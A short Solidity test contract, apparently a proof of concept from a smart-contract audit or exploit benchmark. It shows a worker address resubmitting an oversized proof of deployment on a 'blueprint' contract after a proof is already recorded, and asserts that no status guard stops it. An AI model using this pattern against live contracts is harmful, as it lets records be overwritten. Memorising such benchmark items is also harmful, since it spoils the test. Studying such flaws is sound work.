// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address worker = address(0x1234);
        _attacker(worker);

        bytes32 pid = keccak256("proj-l03");
        string memory prop = "proposal";
        string memory url = "http://x";

        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof1");

        string memory big = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
        vm.prank(worker);
        bool ok;
        try blueprint.submitProofOfDeployment(pid, reqId, big) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "second submission blocked by status guard");
    }
}
